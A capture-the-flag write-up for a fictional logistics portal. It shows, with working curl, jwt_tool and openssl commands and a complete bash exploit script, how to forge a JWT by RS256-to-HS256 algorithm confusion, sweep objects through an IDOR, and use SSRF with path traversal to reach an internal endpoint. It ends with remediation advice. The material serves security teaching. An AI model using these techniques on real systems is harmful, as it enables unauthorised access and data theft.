[README.md](https://github.com/user-attachments/files/35648209/README.md)
# Harrowgate Bonded Logistics — CTF Writeup

Nov 29, 2026 · @AlphaNorse

> Target: `http://<ip>:8080` web portal and its `/api`. Black-box, starting from a self-service clerk account. Objective: recover the bonded release authorisation key (`FLAG{...}`).

## Overview and objective

The portal signs its session tokens with RS256 and also publishes the matching public key, so a low-privilege clerk can forge a `provisioning` token, read other tenants' records through an unprotected object reference, and steer the back-office export routine into a server-side request that returns the sealed bonded release key.

**Scenario.** Harrowgate Bonded Logistics runs an internal operations approval portal. Floor clerks raise consignment-release requests; a back-office routine acts on them under a dedicated `provisioning-service` account. The authorisation key the challenge asks for is produced only when that routine completes a *manifest export* — an action a clerk cannot invoke directly.

**Access given.** A self-service clerk account at `http://<ip>:8080` and its `/api` interface. Registration is open.

**Objective.** Recover the bonded release authorisation key stamped onto a released consignment. Flag format: `FLAG{...}`.

**The vulnerability chain.** Five linked weaknesses, each enabling the next:

1. **Information disclosure** — a route index and an audit log name the privileged operation, the service identity, and the exposed signing key.
2. **JWT algorithm confusion (RS256 → HS256)** — the published public key is used as an HMAC secret to forge `role: provisioning`.
3. **Broken object-level authorization (IDOR/BOLA)** — unscoped `/api/requests/<id>` and `/api/results/<id>` leak the real internal manifest identifiers.
4. **Server-side request forgery (SSRF)** — the export fetches an internal microservice using a client-controlled reference.
5. **Path traversal on the SSRF target** — climbing from `/manifests/` to the internal `/internal/release/<id>` endpoint emits the sealed key.

Each stage below is black-box and reproducible with standard Linux command-line tooling.

## Tooling and methodology

This is a black-box web/API target, so the work is HTTP request crafting and response analysis, not binary reverse engineering. The whole chain is reproducible from a shell.

| Tool | Role in this challenge | Reference |
| --- | --- | --- |
| [`curl`](https://curl.se/docs/manpage.html) | Every request: register, login, enumerate, forge-token replay | curl.se |
| [`jq`](https://jqlang.github.io/jq/manual/) | Parse and filter JSON API responses | jqlang.github.io |
| [`jwt_tool`](https://github.com/ticarpi/jwt_tool/wiki) | Decode JWTs and run the RS256→HS256 confusion attack | ticarpi/jwt\_tool |
| [`openssl`](https://docs.openssl.org/master/man1/openssl-dgst/) | Manual HMAC signing of the forged token | openssl.org |
| [`python3`](https://docs.python.org/3/library/hmac.html) | Scripting the forge and sweeps when a one-liner is awkward | docs.python.org |
| [`ffuf`](https://github.com/ffuf/ffuf) / [`gobuster`](https://github.com/OJ/gobuster) | Endpoint and object-id enumeration | ffuf / gobuster |
| [Burp Suite](https://portswigger.net/burp) / [mitmproxy](https://docs.mitmproxy.org/stable/) | Intercept, repeat, and tamper requests; the JWT Editor extension forges tokens (pure Java, no Python deps) | portswigger / mitmproxy |

**Methodology.** The approach follows the OWASP testing flow — enumerate the surface, analyse authentication and authorization, then probe each trust boundary ([OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/), [OWASP API Security Project](https://owasp.org/www-project-api-security/)). Findings are driven by what the application itself discloses (route index, audit log, error messages) rather than guesswork.

## Step 1 — Recon and enumeration

Registering and logging in yields an RS256 JWT whose own route index then advertises the entire API, including the signing key and an audit log that names the privileged operation.

**Register and log in.** Self-service registration returns `201`; login returns a bearer token.

```bash
IP=10.3.235.70; BASE=http://$IP:8080
curl -s $BASE/api/register -H 'Content-Type: application/json' \
  -d '{"username":"recon","password":"Recon!2345","email":"recon@harrowgate.local"}'
TOKEN=$(curl -s $BASE/api/login -H 'Content-Type: application/json' \
  -d '{"username":"recon","password":"Recon!2345"}' | jq -r .token)
```

**Decode the token.** The claims reveal the authorization model — a `role` and a tenant `unit_id` — which are the two levers later. `jwt_tool` (or a `base64 -d` of the middle segment) decodes it without the key ([JWT structure, RFC 7519](https://datatracker.ietf.org/doc/html/rfc7519#section-3)):

```bash
jwt_tool "$TOKEN"            # header + claims, pretty-printed
# claims: {"sub":"...","username":"recon","unit_id":"UNIT-ALPHA","role":"clerk",...}
```

**Map the API.** The root returns a self-describing route index — a common and useful source of attack surface:

```bash
curl -s $BASE/api -H "Authorization: Bearer $TOKEN" | jq .
```

It lists `/api/me`, `/api/units`, `/api/consignments[/<id>]`, `/api/requests[/<id>]`, **`/api/results/<id>`**, `/api/audit`, `/api/dashboard`, and two keys of interest: **`/.well-known/jwks.json`** and **`/api/keys/public.pem`**.

**Read the audit log — the oracle.** It discloses exactly how the key is produced and by whom:

```bash
curl -s $BASE/api/audit -H "Authorization: Bearer $TOKEN" | jq '.events[]'
# actor: provisioning-service | operation: release-manifest-export
# result: authorised        | role: provisioning | unit_id: UNIT-BRAVO
```

Three facts fall out, each pointing at a later step: the privileged operation is `release-manifest-export`; it is authorised only for `role: provisioning`; and the server publishes its JWT public key. Enumerating object ids or hidden routes beyond the index can be automated with `ffuf` ([fuzzing guide](https://github.com/ffuf/ffuf#usage)):

```bash
ffuf -u $BASE/api/FUZZ -H "Authorization: Bearer $TOKEN" \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -mc 200,401,403
```

## Step 2 — JWT algorithm confusion (RS256 → HS256)

Because the server verifies RS256 tokens with a public key it also publishes, a token re-signed as HS256 using that public key as the HMAC secret passes verification — letting us forge `role: provisioning`.

**Why it works.** RS256 is asymmetric: the server signs with a private key and verifies with the public key. HS256 is symmetric: the same secret both signs and verifies. A verifier that trusts the token header's `alg` and feeds its one configured key into whichever algorithm the attacker names will, for an attacker-chosen `alg: HS256`, use the *public* key as an HMAC secret. That key is public, so anyone can mint a valid signature. This is the classic flaw from [Auth0's 2015 disclosure](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/) and is catalogued as [CWE-347: Improper Verification of Cryptographic Signature](https://cwe.mitre.org/data/definitions/347.html); the algorithm field is defined in [RFC 7518 (JWA)](https://datatracker.ietf.org/doc/html/rfc7518#section-3.1) and the attack is walked through in [PortSwigger's algorithm-confusion lab](https://portswigger.net/web-security/jwt/algorithm-confusion).

**Get the public key.** The portal hands it over directly (otherwise it can be reconstructed from the JWKS modulus/exponent with a tool like [`jwt_tool`](https://github.com/ticarpi/jwt_tool/wiki/Attack-Methodology) or [`jwk-to-pem`](https://github.com/ticarpi/jwt_tool)):

```bash
curl -s $BASE/api/keys/public.pem -o public.pem
```

**Forge with `jwt_tool`.** The `-X k` exploit performs the RSA/HMAC key confusion, signing with the supplied public key; `-pc`/`-pv` tamper a claim:

```bash
jwt_tool "$TOKEN" -X k -pk public.pem -I -pc role -pv provisioning
```

**Forge with Burp Suite (JWT Editor extension).** A dependency-free fallback if `jwt_tool` misbehaves on Kali — [JWT Editor](https://github.com/portswigger/jwt-editor) is a pure-Java BApp (install from Burp's *Extensions → BApp Store*), so it needs no `pip` or Jython. Following [PortSwigger's algorithm-confusion walkthrough](https://portswigger.net/web-security/jwt/algorithm-confusion):

1. Send a request carrying your clerk JWT to **Repeater**.
2. **JWT Editor Keys** tab → *New RSA Key* → paste the PEM from `/api/keys/public.pem`.
3. In **Decoder**, Base64-encode that exact PEM text.
4. **JWT Editor Keys** → *New Symmetric Key* → *Generate*, then overwrite the `k` value with the Base64 blob from step 3.
5. In Repeater's **JSON Web Token** tab, set `role` to `provisioning` (and `unit_id` to `UNIT-BRAVO`).
6. Click **Sign**, select that symmetric key, choose **HS256**, and leave *Don't modify header* unchecked so the header `alg` becomes `HS256`. Send — the server accepts the forged token.

The result matches the `jwt_tool` and `openssl` forges above; only the signing tool differs. Because JWT Editor runs on the JVM, it sidesteps the Python package problems that sometimes block `jwt_tool` on a fresh Kali install.

**Forge manually (no library).** Mainstream JWT libraries deliberately refuse to HMAC-sign with an RSA key, so the clearest path is to build the token by hand. The HMAC secret must be the *exact bytes* of the PEM as the server loads it:

```bash
hdr=$(printf '{"alg":"HS256","typ":"JWT"}' | openssl base64 -A | tr '+/' '-_' | tr -d '=')
pld=$(printf '{"sub":"recon","username":"recon","unit_id":"UNIT-ALPHA","role":"provisioning"}' \
      | openssl base64 -A | tr '+/' '-_' | tr -d '=')
sig=$(printf '%s' "$hdr.$pld" \
      | openssl dgst -sha256 -mac HMAC -macopt "key:$(cat public.pem)" -binary \
      | openssl base64 -A | tr '+/' '-_' | tr -d '=')
FORGED="$hdr.$pld.$sig"
```

**Confirm the forge landed** before using it — `/api/me` should now echo the elevated role:

```bash
curl -s $BASE/api/me -H "Authorization: Bearer $FORGED" | jq .role   # -> "provisioning"
```

Note the real gate is the `role` claim; the `unit_id` claim is set later to the bonded unit (`UNIT-BRAVO`) once we know which tenant owns the target data. References: [RFC 7519 (JWT)](https://datatracker.ietf.org/doc/html/rfc7519), [RFC 7515 (JWS)](https://datatracker.ietf.org/doc/html/rfc7515), [PortSwigger JWT attacks](https://portswigger.net/web-security/jwt).

## Step 3 — Broken object-level authorization (IDOR)

The request and result endpoints return any object by id without checking ownership, so sweeping low ids exposes the seeded records — and with them the real internal `manifest_ref` identifiers the export actually needs.

**The gap.** `GET /api/requests/<id>` and `GET /api/results/<id>` take a predictable sequential id (`REQ-0001`, `REQ-0002`, …) and never verify that the caller owns it. This is [OWASP API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-level-authorization/) / [CWE-639: Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html); see also [PortSwigger's IDOR material](https://portswigger.net/web-security/access-control/idor).

**Why it matters here.** Our own requests began at `REQ-0006`, so `REQ-0001`–`REQ-0005` are pre-seeded fixtures — including the legitimate release the audit log referenced. Reading them leaks the manifest identifiers the back-office routine uses internally.

**Sweep the objects.** A short loop walks the id space and prints anything with a real `manifest_ref`:

```bash
for n in $(seq -w 1 20); do
  echo "== REQ-$(printf '%04d' $n) =="
  curl -s "$BASE/api/requests/REQ-$(printf '%04d' $n)" -H "Authorization: Bearer $TOKEN" \
    | jq -c '{id, requested_operation, manifest_ref, unit_id, owner_id}'
done
```

The plain **clerk** token is enough — proof the control is missing, not merely bypassable with the forged role. The seeded records yield two internal references:

| Manifest ref | Consignment | Bonded | Customs status |
| --- | --- | --- | --- |
| `MR-1b8820` | CONS-5519 | no | released (decoy) |
| `MR-7c3f9a` | CONS-5521 | **yes** | cleared-pending-release |

`MR-7c3f9a` is the bonded manifest — the one whose release carries the bonded authorisation key. These ids (`MR-...`), not the consignment ids (`CONS-...`), are what the export endpoint resolves, which is why earlier attempts that passed a consignment id produced an empty manifest. Step 4 feeds `MR-7c3f9a` into the export.

## Step 4 — SSRF and path traversal to the internal release endpoint

The export routine fetches an internal microservice using the client-supplied `manifest_ref` in the URL path, so traversing out of `/manifests/` into `/internal/release/<id>` makes the server request the sealed-key endpoint on our behalf.

**Raise the export as `provisioning`.** With the forged role, `release-manifest-export` is accepted (as a clerk it returns `403`). Supplying `manifest_ref` first exposes the back end:

```bash
curl -s $BASE/api/requests -H "Authorization: Bearer $FORGED" \
  -H 'Content-Type: application/json' \
  -d '{"requested_operation":"release-manifest-export","manifest_ref":"CONS-5521"}'
```

The result leaks the internal call and its shape — this is the SSRF ([OWASP API7:2023 SSRF](https://owasp.org/API-Security/editions/2023/en/0xa7-server-side-request-forgery/), [CWE-918](https://cwe.mitre.org/data/definitions/918.html), [PortSwigger SSRF](https://portswigger.net/web-security/ssrf)):

```text
"error":"404 ... NOT FOUND for url: http://manifest-svc:8070/manifests/CONS-5521"
```

The routine builds `http://manifest-svc:8070/manifests/<manifest_ref>` and fetches it server-side. `CONS-` ids 404 because the service is keyed by `MR-` ids.

**Resolve the real manifest.** Feeding the `MR-7c3f9a` id from Step 3 returns the bonded manifest, whose body names where the key is emitted:

```bash
curl -s $BASE/api/requests -H "Authorization: Bearer $FORGED" \
  -H 'Content-Type: application/json' \
  -d '{"requested_operation":"release-manifest-export","manifest_ref":"MR-7c3f9a"}' | jq -r .
# _links.release = http://manifest-svc:8070/internal/release/MR-7c3f9a
# note: "Bonded release authorisation is sealed. Emitted only ... via the internal release endpoint."
```

**Probe the traversal.** Because `manifest_ref` is concatenated into the URL path, a `..` segment is resolved server-side — confirmed by it returning the service index, which lists both routes:

```bash
curl -s $BASE/api/requests -H "Authorization: Bearer $FORGED" \
  -H 'Content-Type: application/json' -d '{"requested_operation":"release-manifest-export","manifest_ref":".."}'
# -> {"endpoints":["/manifests/<ref>","/internal/release/<ref>"],"service":"manifest-svc"}
```

**Reach the sealed endpoint.** Set `manifest_ref` to climb out of `/manifests/` into `/internal/release/<MR>`:

```text
manifest_ref = ../internal/release/MR-7c3f9a
  -> http://manifest-svc:8070/manifests/../internal/release/MR-7c3f9a
  -> http://manifest-svc:8070/internal/release/MR-7c3f9a     (normalised server-side)
```

```bash
curl -s $BASE/api/requests -H "Authorization: Bearer $FORGED" \
  -H 'Content-Type: application/json' \
  -d '{"requested_operation":"release-manifest-export","manifest_ref":"../internal/release/MR-7c3f9a"}' \
  | jq -r '.authorisation_key // .manifest'   # -> FLAG{...}
```

The SSRF turns the provisioning routine into a proxy that fetches an endpoint it alone is meant to reach, returning the bonded release authorisation key. If `curl`/`requests` collapses the `..` before sending, use an encoded form (`..%2finternal%2frelease%2fMR-7c3f9a`) so the dots survive to the server; the [OWASP SSRF prevention cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html) explains why path-based trust like this fails.

## Full exploit chain

Five weaknesses compose into one path from an open registration form to the bonded key: register, forge a `provisioning` token off the public key, read seeded records for the real manifest id, then SSRF-traverse into the internal release endpoint.

&#91;embedded content: attack chain · 5 steps to the bonded key\]

Each disclosure forces the next pivot; the accented box is the sealed bonded key.

```bash
#!/usr/bin/env bash
set -euo pipefail
IP=10.3.235.70; BASE=http://$IP:8080
U=exp; P='Exp!2345'

# 1. Register + login (clerk)
curl -s $BASE/api/register -H 'Content-Type: application/json' \
  -d "{\"username\":\"$U\",\"password\":\"$P\",\"email\":\"$U@h.local\"}" >/dev/null
TOKEN=$(curl -s $BASE/api/login -H 'Content-Type: application/json' \
  -d "{\"username\":\"$U\",\"password\":\"$P\"}" | jq -r .token)

# 2. IDOR: recover the bonded manifest id from the seeded records (clerk token suffices)
for n in $(seq -w 1 10); do
  curl -s "$BASE/api/requests/REQ-$(printf '%04d' $n)" -H "Authorization: Bearer $TOKEN" \
    | jq -r 'select(.manifest_ref!="") | .manifest_ref'
done | sort -u          # -> MR-1b8820, MR-7c3f9a (bonded)
MR=MR-7c3f9a

# 3. Forge role=provisioning via RS256->HS256 confusion
curl -s $BASE/api/keys/public.pem -o public.pem
hdr=$(printf '{"alg":"HS256","typ":"JWT"}' | openssl base64 -A | tr '+/' '-_' | tr -d '=')
pld=$(printf '{"sub":"%s","username":"%s","unit_id":"UNIT-BRAVO","role":"provisioning"}' "$U" "$U" \
      | openssl base64 -A | tr '+/' '-_' | tr -d '=')
sig=$(printf '%s' "$hdr.$pld" | openssl dgst -sha256 -mac HMAC -macopt "key:$(cat public.pem)" -binary \
      | openssl base64 -A | tr '+/' '-_' | tr -d '=')
FORGED="$hdr.$pld.$sig"

# 4. SSRF + path traversal into the internal release endpoint -> the key
curl -s $BASE/api/requests -H "Authorization: Bearer $FORGED" -H 'Content-Type: application/json' \
  -d "{\"requested_operation\":\"release-manifest-export\",\"manifest_ref\":\"../internal/release/$MR\"}" \
  | grep -oE 'FLAG\{[^}]+\}'
```

Each pivot is forced by the previous disclosure: the audit log names the operation and role; the public key enables the forge; the IDOR supplies the id the SSRF needs; the traversal turns a partial-path fetch into full control of the internal request.

## Remediation

Each link in the chain has a well-established fix; closing any one of them breaks the exploit, but all should be addressed in defence in depth.

| Vulnerability | Fix |
| --- | --- |
| JWT algorithm confusion | Pin the expected algorithm server-side (`alg: RS256` only) and reject any token whose header says otherwise; never let the token choose the verification algorithm. Use a vetted library configured with an allow-list. ([OWASP JWT Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html), [PortSwigger](https://portswigger.net/web-security/jwt/algorithm-confusion)) |
| Public key exposed as HMAC-usable secret | Serving a public key is normal, but verification must be bound to asymmetric validation only, so the public key can never double as a symmetric secret. Consider separate keys per algorithm. |
| Broken object-level authorization (IDOR) | Enforce an ownership/tenant check on every object fetch (`request.owner == caller` and matching `unit_id`); do not rely on unguessable ids. Prefer non-sequential identifiers as defence in depth. ([OWASP API1:2023](https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-level-authorization/)) |
| Privilege via client-set fields | Treat `role`, `unit_id`, `acting_identity` as server-controlled; never accept them from the token or request body for authorization decisions (mass-assignment hardening). |
| SSRF via `manifest_ref` | Never build an internal URL from client input. Map the reference through a server-side allow-list of known manifest ids; validate the id format strictly. ([OWASP API7:2023](https://owasp.org/API-Security/editions/2023/en/0xa7-server-side-request-forgery/), [SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)) |
| Path traversal into internal routes | Canonicalize and reject `..` and encoded traversal before use; segment internal services on a network that refuses unexpected paths; require the back-office routine to authenticate to `manifest-svc` rather than trusting its network position. |

**Architecture.** The internal `manifest-svc` trusted any caller that could reach it (`scope: internal` was enforced only by network reachability). Internal services should authenticate their callers and authorize per-request, so that an SSRF foothold does not equal full access.

## References

**Standards and specifications**

- [RFC 7519 — JSON Web Token (JWT)](https://datatracker.ietf.org/doc/html/rfc7519)
- [RFC 7515 — JSON Web Signature (JWS)](https://datatracker.ietf.org/doc/html/rfc7515)
- [RFC 7518 — JSON Web Algorithms (JWA)](https://datatracker.ietf.org/doc/html/rfc7518)
- [CWE-347 — Improper Verification of Cryptographic Signature](https://cwe.mitre.org/data/definitions/347.html)
- [CWE-639 — Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html)
- [CWE-918 — Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html)

**OWASP**

- [OWASP API Security Project](https://owasp.org/www-project-api-security/) — API1:2023 BOLA, API7:2023 SSRF
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP JWT Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)

**Technique write-ups**

- [Auth0 — Critical vulnerabilities in JSON Web Token libraries (2015)](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/)
- [PortSwigger — JWT attacks](https://portswigger.net/web-security/jwt) and [algorithm confusion](https://portswigger.net/web-security/jwt/algorithm-confusion)
- [PortSwigger — IDOR / access control](https://portswigger.net/web-security/access-control/idor)
- [PortSwigger — SSRF](https://portswigger.net/web-security/ssrf)

**Tools**

- [`jwt_tool`](https://github.com/ticarpi/jwt_tool) and its [attack methodology wiki](https://github.com/ticarpi/jwt_tool/wiki/Attack-Methodology)
- [`curl`](https://curl.se/docs/) · [`jq`](https://jqlang.github.io/jq/) · [`ffuf`](https://github.com/ffuf/ffuf) · [`gobuster`](https://github.com/OJ/gobuster) · [mitmproxy](https://docs.mitmproxy.org/stable/) · [Burp Suite](https://portswigger.net/burp)

*Note: deep links to the OWASP API 2023 entries resolve from the project page above if any individual slug changes; CWE and RFC links are stable identifiers.*
